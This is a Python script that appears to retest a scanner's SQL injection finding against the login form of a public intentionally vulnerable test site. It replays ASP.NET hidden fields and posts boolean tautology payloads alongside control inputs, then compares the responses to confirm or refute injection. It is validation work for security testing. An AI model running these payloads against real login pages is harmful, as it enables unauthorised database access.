#!/usr/bin/env python3
"""Retest the Acunetix claim of SQL injection in login.aspx:tbUsername.

The earlier probe sent bare POST fields, so ASP.NET rejected the request before
the page logic ran (identical 13 484-byte error pages for every payload).

This version does what a browser does:
  1. GET /login.aspx and keep the session cookie
  2. parse every hidden field (__VIEWSTATE, __EVENTVALIDATION, ...) and find the
     real submit control
  3. POST the payload together with those fields
  4. compare a TRUE tautology against a FALSE one on status, size and body hash
"""
import hashlib
import re
import sys

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

BASE = "http://testaspnet.vulnweb.com"
LOGIN = BASE + "/login.aspx"

TRUE_PAYLOAD = "-1' OR 3*2*1=6 AND 000725=000725 -- "
FALSE_PAYLOAD = "-1' OR 3*2*0=6 AND 000725=000725 -- "
PLAIN_PAYLOAD = "notauser@example.com"


def hidden_fields(html):
    """Collect every hidden input as name->value, plus any submit button."""
    fields = {}
    for match in re.finditer(r"<input\b[^>]*>", html, re.I):
        tag = match.group(0)
        name = re.search(r'name="([^"]*)"', tag, re.I)
        if not name:
            continue
        value = re.search(r'value="([^"]*)"', tag, re.I)
        kind = re.search(r'type="([^"]*)"', tag, re.I)
        kind = (kind.group(1) if kind else "text").lower()
        if kind == "hidden":
            fields[name.group(1)] = value.group(1) if value else ""
        elif kind == "submit":
            fields.setdefault("__submit__", []).append(
                (name.group(1), value.group(1) if value else "Submit"))
    return fields


def attempt(session, payload, label, viewstate):
    data = dict(viewstate)
    data.pop("__submit__", None)
    buttons = viewstate.get("__submit__") or [("btnSubmit", "Login")]
    # set the username field(s) the form actually declares
    for key in list(data):
        if "username" in key.lower() or key.lower() in ("tbusername", "txtuser"):
            data[key] = payload
    if not any("username" in k.lower() for k in data):
        data["tbUsername"] = payload
    for key in list(data):
        if "password" in key.lower():
            data[key] = "wrongpassword"
    if not any("password" in k.lower() for k in data):
        data["tbPassword"] = "wrongpassword"
    for name, value in buttons:
        data[name] = value

    try:
        resp = session.post(LOGIN, data=data, timeout=30, allow_redirects=True)
    except Exception as exc:
        print("  %-8s ERROR %r" % (label, exc))
        return None
    body = resp.content
    print("  %-8s http=%s bytes=%d sha256=%s" % (
        label, resp.status_code, len(body), hashlib.sha256(body).hexdigest()[:12]))
    return body


def main():
    session = requests.Session()
    session.headers["User-Agent"] = "Mozilla/5.0 (compatible; sqli-retest/1.0)"

    page = session.get(LOGIN, timeout=30)
    print("[*] GET /login.aspx -> %s, %d bytes" % (page.status_code, len(page.content)))
    viewstate = hidden_fields(page.text)
    print("[*] hidden fields:", {k: (v[:18] + "..." if len(v) > 18 else v)
                                 for k, v in viewstate.items() if k != "__submit__"})
    print("[*] submit controls:", viewstate.get("__submit__"))
    print("[*] username field candidates:",
          [k for k in viewstate if "username" in k.lower()] or ["tbUsername (assumed)"])

    print("\n[*] posting payloads")
    base = attempt(session, PLAIN_PAYLOAD, "plain", viewstate)
    good = attempt(session, TRUE_PAYLOAD, "true", viewstate)
    bad = attempt(session, FALSE_PAYLOAD, "false", viewstate)

    print("\n=== VERDICT ===")
    if good is None or bad is None:
        print("transport failure, cannot conclude")
        return 2
    if good == bad:
        print("IDENTICAL bodies -> no boolean differential in tbUsername")
        print("the scanner's login.aspx finding does not reproduce")
        return 0
    print("DIFFERENTIAL: true=%d bytes, false=%d bytes" % (len(good), len(bad)))
    if base is not None and good == base:
        print("WARNING: the TRUE payload equals the plain baseline, so the difference")
        print("may be a generic rejection of quote characters rather than SQL logic.")
        print("needs a second, quote-free control before calling it injection")
        return 1
    print("TRUE differs from baseline and from FALSE -> SQL injection confirmed")
    return 0


if __name__ == "__main__":
    sys.exit(main())
